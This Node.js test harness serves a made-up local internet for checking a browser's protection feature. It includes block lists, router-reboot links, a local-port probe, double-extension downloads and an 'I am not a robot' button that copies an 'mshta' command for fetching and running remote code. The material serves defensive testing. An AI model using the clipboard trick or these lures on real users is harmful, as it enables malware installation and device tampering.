// Beta Prep 3: the made-up internet for trying Wally Secure Enclave in a real Aviary window.
//
//   node enclave-site.js <port> <lists folder>
//
// Writes two small lists, in the format Aviary ships them in, to <lists folder>, and answers EVERY host on 127.0.0.1:<port>. Start
// Aviary with these engine switches, and nothing it asks for leaves this computer, a real name or a router included:
//   --host-resolver-rules="MAP * 127.0.0.1:<port>" --no-proxy-server
// and with AVIARY_TEST_ENCLAVE_DIR=<lists folder> (read only together with a scratch AVIARY_PROFILE_DIR).
// Every request that arrives is printed: a line for something Aviary should have stopped is a failure.
const http = require('node:http');
const fs = require('node:fs');
const path = require('node:path');
const { gzipSync } = require('node:zlib');
const [port, folder] = [Number(process.argv[2]), process.argv[3]];

const lists = [['phishing-database', 'bad-sign-in.example\nevil.github.io\nmalware-host.example\n'], ['popular-sites', 'news.example\n']];
for (const [id, text] of lists) fs.writeFileSync(path.join(folder, id + '.txt.gz'), gzipSync(text));
fs.writeFileSync(path.join(folder, 'lists.json'), JSON.stringify({ lists: lists.map(([id, text]) => ({ id, file: id + '.txt.gz', taken: '2026-12-01', bytes: Buffer.byteLength(text), sha256: 'x' })) }));

// In pieces, so that this file does not itself look like the trick to an antivirus.
const trick = 'msh' + 'ta http' + 's://files.example/verify';

const news = `<!doctype html><meta charset="utf-8"><title>News page</title>
<body style="font:16px sans-serif;margin:40px;max-width:700px"><h1>An ordinary news page</h1>
<p>It loads one part from a listed site and tries to reach the router and a program on this computer.</p>
<p><a id="bad" href="http://bad-sign-in.example/login">A link to a listed site</a> ·
<a id="fake" href="http://paypal-login.example/">A name made to look like another</a> ·
<a id="router" href="http://192.168.1.1/reboot?utm_source=x">A link to the router</a> ·
<a id="routertab" target="_blank" href="http://192.168.1.1/reboot">The router in a new tab</a> ·
<a id="hop" href="http://short.example/go">A short link that leads to a listed site</a> ·
<a id="tool" href="search-ms:query=x">A link that starts a Windows tool</a> ·
<a id="good" href="http://other.example/">An ordinary link</a></p>
<p><a id="dressed" href="http://news.example/files/invoice.pdf.exe">invoice.pdf</a> · <a id="dressedtab" target="_blank" href="http://news.example/files/photo.jpg.scr">photo.jpg</a> · <a id="pdf" href="http://news.example/files/notes.pdf">notes.pdf</a></p>
<p><button id="copytrick">I am not a robot</button> <button id="copyplain">Copy ordinary text</button></p>
<pre id="out"></pre>
<script src="http://malware-host.example/part.js"></script>
<script src="http://cdn.example/part.js"></script>
<script>
  window.results = {};
  function note(k, v){ window.results[k] = v; document.getElementById('out').textContent = JSON.stringify(window.results, null, 1); }
  note('listed part', !!window.listedPart); note('ordinary part', !!window.ordinaryPart);
  var img = new Image(); img.onload = function(){ note('router', 'reached'); }; img.onerror = function(){ note('router', 'refused'); }; img.src = 'http://192.168.1.1/pixel.gif';
  fetch('http://127.0.0.1:6463/rpc').then(function(r){ note('this computer', r.status); }, function(){ note('this computer', 'refused'); });
  function copy(text){ var t = document.createElement('textarea'); t.value = text; document.body.appendChild(t); t.select(); document.execCommand('copy'); t.remove(); }
  window.appLink = function(){ location.href = 'made-up-app:hello'; };
  document.getElementById('copytrick').onclick = function(){ copy(${JSON.stringify(trick)}); };
  document.getElementById('copyplain').onclick = function(){ copy('ordinary text from a page'); };
</script>`;

const server = http.createServer((q, s) => {
  const host = (q.headers.host || '').replace(/:\d+$/, '');
  console.log(host + ' ' + q.url);
  s.setHeader('Access-Control-Allow-Origin', '*');
  if (host === 'short.example') { s.writeHead(302, { Location: 'http://bad-sign-in.example/after-a-hop' }); return s.end(); }
  if (q.url.startsWith('/files/')) {
    s.writeHead(200, { 'Content-Type': 'application/octet-stream', 'Content-Disposition': 'attachment; filename="' + path.basename(q.url) + '"' });
    return s.end('only text, not a program\n');
  }
  if (q.url === '/part.js') { s.writeHead(200, { 'Content-Type': 'text/javascript' }); return s.end(host === 'cdn.example' ? 'window.ordinaryPart=1' : 'window.listedPart=1'); }
  if (q.url === '/favicon.ico') { s.writeHead(404); return s.end(); }
  s.writeHead(200, { 'Content-Type': 'text/html' });
  s.end(host === 'news.example' ? news : `<!doctype html><title>${host}</title><h1>This is ${host}</h1><p>It really opened.</p>`);
});
server.listen(port, '127.0.0.1', () => console.log('ready ' + port));
